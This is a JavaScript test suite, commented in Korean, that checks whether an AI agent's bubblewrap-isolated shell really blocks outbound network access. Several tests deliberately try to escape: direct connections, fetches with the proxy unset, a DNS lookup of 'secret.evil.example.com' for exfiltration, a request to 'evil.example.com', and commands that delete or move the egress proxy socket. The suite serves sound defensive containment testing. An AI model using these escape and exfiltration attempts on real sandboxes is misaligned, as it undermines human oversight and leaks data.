/**
 * 실제로 네트워크를 뗀 셸에서 밖으로 나가려고 해 본다. bubblewrap 이 도는 리눅스에서만 돈다. 그 밖에서는 건너뛰고,
 * REQUIRE_NET_ISOLATION=1 이면 건너뛰지 않고 실패한다.
 */
import { describe, it, before, after } from 'node:test'
import assert from 'node:assert/strict'
import http from 'node:http'
import net from 'node:net'
import { existsSync, mkdtempSync, rmSync } from 'node:fs'
import os from 'node:os'
import path from 'node:path'

import { BUNDLED_BWRAP, initToolSandbox, toolSandboxState } from './tool-sandbox.js'
import { beginTurnIsolation, onEgressPolicyChange, prepareSocketPath, setEgressRoute, setOpenShellStopper } from './net-isolation.js'
import { openNetworkShells, stopOpenNetworkShells } from './open-network-shells.js'
import { startInjectionBroker } from './proxy/bootstrap.js'
import { CertManager } from './proxy/cert-manager.js'
import { runBash } from './tools/bash.js'

const exists = (p) => p === '/usr/bin/bwrap' || (p === BUNDLED_BWRAP && existsSync(p))
if (process.platform === 'linux') initToolSandbox({ exists })
const { available, reason } = toolSandboxState().network
const skip = available || process.env.REQUIRE_NET_ISOLATION === '1' ? false : `네트워크를 뗄 수 없는 곳: ${toolSandboxState().reason ?? reason}`

describe('네트워크를 뗀 셸(실제 bubblewrap)', { skip }, () => {
  let dir, broker, outside, outsideHits
  const locked = { networkIsolation: 'required', cwd: '/tmp' }
  const node = (script) => runBash({ command: `node -e "${script}"` }, locked)

  before(async () => {
    assert.equal(available, true, reason)
    dir = mkdtempSync(path.join(os.tmpdir(), 'live-'))
    process.env.AGENT_RUNNER_JOBS_DIR = path.join(dir, 'jobs')
    outsideHits = []
    outside = http.createServer((req, res) => { outsideHits.push(req.url); res.end('outside') })
    await new Promise((r) => outside.listen(0, '0.0.0.0', r))
    const socketPath = prepareSocketPath()
    broker = await startInjectionBroker({ secrets: [], certManager: new CertManager({ baseDir: dir }), isolatedSocket: socketPath, egress: { mode: 'enforce', allowHosts: ['ok.example.com'] } })
    assert.equal(broker.isolatedError, null)
    process.env.DAIOPS_INJECTION_PROXY_URL = broker.proxyUrl
    setEgressRoute({ port: broker.proxyPort, socketPath, isEnforcing: () => broker.proxy.isEnforcing() })
    setOpenShellStopper(stopOpenNetworkShells)
  })
  after(async () => {
    delete process.env.DAIOPS_INJECTION_PROXY_URL
    delete process.env.AGENT_RUNNER_JOBS_DIR
    await broker?.proxy.stop()
    await new Promise((r) => outside.close(r))
    rmSync(dir, { recursive: true, force: true })
  })

  const hostAddress = () => Object.values(os.networkInterfaces()).flat().find((a) => a.family === 'IPv4')?.address
  const dial = (host, port) => `require('net').connect(${port},'${host}').on('connect',()=>{console.log('CONNECTED');process.exit()}).on('error',e=>console.log(e.code))`

  it('프록시 변수를 지우고 직접 접속해도 나가지 못한다', async () => {
    const port = outside.address().port
    for (const host of ['127.0.0.1', hostAddress(), '1.1.1.1']) {
      const r = await node(dial(host, port))
      assert.doesNotMatch(r.content, /CONNECTED/, `${host}: ${r.content}`)
    }
    const r = await runBash({ command: `unset HTTP_PROXY HTTPS_PROXY http_proxy https_proxy; ${process.execPath} -e "fetch('http://${hostAddress()}:${port}/x').then(()=>console.log('SENT'),e=>console.log(e.cause?.code))"` }, locked)
    assert.doesNotMatch(r.content, /SENT/)
    assert.deepEqual(outsideHits, [])
  })

  it('이름을 풀지 못한다. DNS 로도 데이터를 내보낼 수 없다', async () => {
    const r = await node("require('dns').resolve4('secret.evil.example.com',(e,a)=>console.log(e?e.code:'RESOLVED'))")
    assert.doesNotMatch(r.content, /RESOLVED/)
  })

  it('러너가 듣는 포트에 닿지 못한다', async () => {
    const runner = net.createServer().listen(0, '127.0.0.1')
    await new Promise((r) => runner.once('listening', r))
    const r = await node(dial('127.0.0.1', runner.address().port))
    assert.match(r.content, /ECONNREFUSED/)
    runner.close()
  })

  it('프록시로는 나간다: 허용하지 않은 곳은 403, 허용 여부는 프록시가 정한다', async () => {
    const r = await node("fetch('http://evil.example.com/').then(async r=>console.log(r.status,await r.text()))")
    assert.match(r.content, /403 .*egress_host_not_allowed/)
    broker.proxy.updateEgressPolicy({ mode: 'enforce', allowHosts: ['ok.example.com'] })
    const allowed = await node("fetch('http://ok.example.com/').then(r=>console.log(r.status))")
    assert.match(allowed.content, /502/) // 이 이름은 없다. 막히지 않고 프록시가 접속을 시도했다는 뜻이다
  })

  it('프록시 소켓을 지우거나 바꿔치기할 수 없다', async () => {
    const r = await runBash({ command: 'rm -f /run/daiops-egress/proxy.sock; mv /run/daiops-egress /run/x; touch /run/daiops-egress/y; ls /run/daiops-egress' }, locked)
    assert.match(r.content, /^.*proxy\.sock$/m)
    assert.doesNotMatch(r.content, /^y$/m)
  })

  it('떼지 않은 셸에서 프록시로 러너 쪽 localhost 에 닿을 수 있어도, 뗀 셸에서는 닿지 못한다', async () => {
    const r = await node(`fetch('http://127.0.0.1:${outside.address().port}/loop',{headers:{}}).then(r=>console.log('GOT',r.status),e=>console.log(e.cause?.code))`)
    assert.match(r.content, /ECONNREFUSED/)
    const raw = await node(`require('http').get({host:'127.0.0.1',port:${broker.proxyPort},path:'http://127.0.0.1:${outside.address().port}/loop'},r=>{console.log('STATUS',r.statusCode);r.resume()})`)
    assert.match(raw.content, /STATUS 403/)
    assert.deepEqual(outsideHits, [])
  })

  it('떼기 시작하면 그 전에 띄운 것을 모두 끝낸다. 남은 자식, 새 세션, 신호를 무시하는 것까지', async () => {
    broker.proxy.updateEgressPolicy(null)
    await onEgressPolicyChange(false)
    const start = async (command) => {
      const r = JSON.parse((await runBash({ command, run_in_background: true }, { cwd: '/tmp' })).content)
      assert.equal(r.note, undefined)
    }
    await start('sleep 60')
    await start('sleep 61 & exit 0')
    await start('setsid sleep 62 & exit 0')
    await start("trap '' TERM; while true; do sleep 1; done")
    await start(`echo 0 > ${path.join(dir, 'jobs')}/$(ls ${path.join(dir, 'jobs')} | tail -1 | sed 's/log$/exit/'); sleep 63`)
    await new Promise((r) => setTimeout(r, 500))
    assert.ok(openNetworkShells().length >= 5)

    broker.proxy.updateEgressPolicy({ mode: 'enforce', allowHosts: [] })
    await beginTurnIsolation('required')
    assert.deepEqual(openNetworkShells(), [])
  })

  it('떼어서 띄운 백그라운드 명령은 다음 턴에도 남는다', async () => {
    const later = JSON.parse((await runBash({ command: 'sleep 60', run_in_background: true }, locked)).content)
    assert.match(later.note, /private localhost/)
    await beginTurnIsolation('required')
    process.kill(later.pid, 0)
    process.kill(-later.pid, 'SIGKILL')
  })

  it('명령의 출력과 종료 코드가 그대로 온다', async () => {
    const r = await runBash({ command: 'echo out; echo err >&2; exit 7' }, locked)
    assert.equal(r.content, 'out\n\n--- stderr ---\nerr\n\n[exit=7]')
    assert.equal(r.is_error, true)
  })

  it('한 명령 안에서 띄운 서버에는 그 명령이 닿는다', async () => {
    const server = await runBash({ command: 'node -e "require(\'http\').createServer((q,s)=>s.end(\'LOCAL\')).listen(3456)" & sleep 1; node -e "fetch(\'http://127.0.0.1:3456\').then(async r=>console.log(await r.text()))"' }, locked)
    assert.match(server.content, /LOCAL/)
  })

  it('차단하지 않는 AI 팀원의 셸은 네트워크가 그대로다', async () => {
    broker.proxy.updateEgressPolicy(null)
    await onEgressPolicyChange(false)
    const r = await runBash({ command: `node -e "${dial('127.0.0.1', outside.address().port)}"` }, { cwd: '/tmp' })
    assert.match(r.content, /CONNECTED/)
  })
})
